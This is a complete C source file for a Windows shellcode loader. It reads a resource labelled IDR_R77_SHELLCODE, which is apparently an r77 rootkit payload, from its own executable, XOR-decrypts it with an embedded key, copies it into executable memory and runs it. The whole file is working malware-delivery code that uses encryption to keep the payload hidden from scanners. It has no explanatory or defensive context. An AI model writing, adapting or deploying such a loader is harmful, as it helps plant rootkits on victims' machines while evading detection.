#include <windows.h>
#include "xor_key.h"

#define IDR_R77_SHELLCODE 103

void RunShellcode(LPVOID shellcode, DWORD size) {
    LPVOID exec = VirtualAlloc(NULL, size, MEM_COMMIT, PAGE_EXECUTE_READWRITE);
    if (!exec) return;
    memcpy(exec, shellcode, size);
    ((void(*)())exec)();
    VirtualFree(exec, 0, MEM_RELEASE);
}

int WINAPI WinMain(HINSTANCE, HINSTANCE, LPSTR, int) {
    HRSRC hRes = FindResourceW(NULL, MAKEINTRESOURCEW(IDR_R77_SHELLCODE), MAKEINTRESOURCEW(10));
    if (!hRes) return 1;
    HGLOBAL hData = LoadResource(NULL, hRes);
    DWORD size = SizeofResource(NULL, hRes);
    LPVOID encrypted = LockResource(hData);
    if (!encrypted) return 1;

    BYTE* buffer = (BYTE*)HeapAlloc(GetProcessHeap(), 0, size);
    if (!buffer) return 1;
    memcpy(buffer, encrypted, size);

    for (size_t i = 0; i < size; i++)
        buffer[i] ^= g_XorKey[i % g_XorKeySize];

    RunShellcode(buffer, size);
    HeapFree(GetProcessHeap(), 0, buffer);
    return 0;
}